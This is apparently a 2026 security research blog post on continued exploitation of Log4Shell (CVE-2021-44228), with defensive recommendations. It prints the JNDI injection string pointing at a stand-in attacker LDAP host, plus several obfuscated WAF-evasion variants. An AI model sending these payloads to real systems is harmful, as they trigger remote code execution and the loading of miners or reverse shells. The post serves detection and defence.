---
title: "Dissecting Log4Shell in the Wild, Years Later"
date: 2026-04-20
author: "OTG Research"
severity: "critical"
summary: "Why CVE-2021-44228 still generates daily honeynet hits, the obfuscation tricks attackers use to evade filters, and what successful callbacks actually pull down today."
tags: ["log4j", "jndi", "rce", "exploitation"]
readingTime: "7 min read"
relatedThreats: ["log4shell-campaign"]
---

## The vulnerability that won't fade

More than four years after disclosure, **Log4Shell** (CVE-2021-44228) remains one of the most probed
vulnerabilities on the internet. Its persistence is a story about scale: countless embedded and
forgotten Java services never got patched, and the exploit string is trivial to spray everywhere.

## Obfuscation arms race

The original payload was a clean `${jndi:ldap://attacker/a}`. Modern scanners wrap it in layers of
Log4j lookups specifically to bypass naive string-matching WAFs:

```text
${jndi:ldap://...}
${${lower:j}ndi:${lower:l}dap://...}
${${::-j}${::-n}${::-d}${::-i}:...}
${jndi:${lower:l}${lower:d}a${lower:p}://...}
```

Each variant resolves to the same `jndi:` lookup at runtime, which is why robust detection must focus
on **behavior** (outbound LDAP/RMI) rather than the request string alone.

## Where the payloads point

Captured callbacks in Q2 most frequently delivered:

1. Cryptocurrency miners targeting Linux hosts.
2. Generic reverse shells for hands-on follow-up.
3. Reconnaissance beacons that simply confirm a vulnerable host for later sale.

## Recommendations

- Patch or virtually-patch any Java service; assume embedded dependencies are affected.
- **Egress-filter** LDAP, RMI, and DNS from application servers.
- Alert on any `jndi:` token across all request fields, normalized for the obfuscations above.
